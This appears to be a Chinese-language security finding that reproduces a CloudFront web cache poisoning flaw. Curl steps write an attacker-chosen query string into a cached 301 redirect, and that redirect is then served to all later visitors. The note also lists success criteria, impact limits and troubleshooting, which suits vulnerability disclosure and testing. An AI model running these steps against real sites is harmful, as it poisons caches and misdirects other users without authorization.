# CloudFront 缓存键只含 path + 源站 301 固化 query → 冷路径重定向 query 注入

> 实例映射：`<WWW>` = 被验证的 www 主域（本例 www.<target>），`<CF_DIST>` = 与它共用同一分发的 CloudFront 分发域名（本例 <dist>.cloudfront.net）。
> 实测 POP：ORD58-P5 / HKG62-P1，固定边缘 IP 3.175.214.27。
> 严重度 medium：可将任意 query 注入该 path 的 301 重定向目标并对后续访问者持久生效；host 部分不可变，不能跨站。

## 1. 前置条件（缺一即不成立）

- 目标站前置 AWS CloudFront，`<WWW>` 是分发的别名域，`<CF_DIST>` 与 `<WWW>` 共用同一分发/同一缓存条目族。
- 源站（nginx 等）对**非 www 的 Host** 返回目录级 `301`，位置为 `https://<WWW><原始 path>`。
- 目标 path 处于「冷」状态：边缘未缓存、TTL 已过期，或命中一个尚无该条目的 POP。
- 匿名即可，无需 Cookie/凭据。
- 只读、温和：用随机合成路径（如 `zzp_<8位随机>.html`），不要拿真实生产页面做预热；每步间隔 ≥3s。

## 2. 步骤与请求

### 2.0 固定 POP（可选但强烈建议）
`curl --resolve <CF_DIST>:443:<边缘IP>` 或保持同一 TLS 连接逐请求改 Host 头（Python http.client 更适合测「同连接不同 Host」）。

### 2.1 确认缓存层与响应形态
```bash
curl -sS -D - -o /dev/null "https://<CF_DIST>/zzp_$(openssl rand -hex 4).html"
```
期望：`HTTP/2 301`、`location: https://<WWW>/zzp_xxxx.html`、`x-cache: Miss from cloudfront`、`via: 1.1 <id>.cloudfront.net (CloudFront)`、`x-amz-cf-pop`。
（本条 301 响应体固定 162 字节、md5 恒定，可作为回归指纹。）

### 2.2 写入带自定义 query 的 301
```bash
P=zzp_$(openssl rand -hex 4).html
curl -sS -D - -o /dev/null "https://<CF_DIST>/$P?a=1"
# -> 301, location: https://<WWW>/$P?a=1, x-cache: Miss
```

### 2.3 证明 query 不进缓存键 / 已被固化
```bash
curl -sS -D - -o /dev/null "https://<CF_DIST>/$P?a=2"
# -> x-cache: Hit from cloudfront, age: 5, location 仍是 .../$P?a=1
curl -sS -D - -o /dev/null "https://<CF_DIST>/$P"      # 无 query
# -> Hit, location 仍是 .../$P?a=1
```

### 2.4 证明 Host 不进缓存键（受害者视角）
```bash
curl -sS -D - -o /dev/null "https://<WWW>/$P"          # 别名域，无 query
# -> Hit from cloudfront, age: 19, location 仍是 .../$P?a=1
```

### 2.5 键归一化边界
```bash
curl -sS -D - -o /dev/null "https://<CF_DIST>//$P"     # 双斜杠
# -> 301, location 被归一化为 https://<WWW>/$P（单斜杠），x-cache: Miss
curl -sS -D - -o /dev/null "https://<WWW>/$P"          # 单斜杠
# -> 302 / 138B / Miss —— 未共享键
```
结论：CF 只归一化 Location 中的路径，缓存键仍按原始 `//path` 与 `/path` 区分，同一语义路径存在两个可独立预热的条目。

## 3. 判据（三条同时成立）

1. 首次请求 `x-cache: Miss` 且 `Location = https://<WWW><path>?<注入query>`；
2. 同 path 换 query 值/去掉 query 均 `x-cache: Hit`，且 Location 仍是第一次写入的 query（query 值不参与键）；
3. 换别名域 `<WWW>` 无 query 请求同样命中，并收到同一 Location（Host 不参与键，毒化对全体用户生效）。

补充信号：多次响应体大小与 md5 完全一致（去掉 Date/Age 差异后），说明是同一条缓存条目。

## 4. 影响与边界

- 可对任意冷路径写下 `301 → https://<WWW><path>?<任意 query>`，并强加给所有后续访问者（www 与分发域名、带不带 query 都一样）。
- host 恒为 `<WWW>`：不能跨站，不能把 Location 指向外部域名。
- 不能替换已缓存的 200 内容：已缓存页面先命中 200，毒化不生效。
- 持续期受该条目 TTL 限制；每次过期/新 POP/新发布路径都可重新投毒。
- 实际价值：把攻击者指定的参数（如营销/统计参数、页面自身消费的 `redirect`/`from`/`lang` 类参数）注入全量用户的落地 URL；若站内某页对 query 有反射/跳转逻辑，可进一步放大。

## 5. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 对 `<CF_DIST>` 的冷路径返回 200 或 302 `/error/` | 源站没有「非 www Host → 301 回 www」规则；前置条件不成立 |
| 冷路径返回 404/400（548B/915B，`x-cache: Error`） | 路径被源站判非法（`..`、`%0d%0a`、尾随空格、分号等），换纯字母数字随机名 |
| `x-cache: Miss` 反复出现、age 不涨 | 命中不支持缓存的响应/不同 POP/TTL 极短；`--resolve` 固定同一 POP 重试 |
| Hit 但 Location 无注入 query | 写入时用的是已缓存条目，先换一条真正冷路径 |
| 换 Host 后拿不到同一 Location | 两个 Host 实际不是同一分发（分别 dig CNAME 核对） |
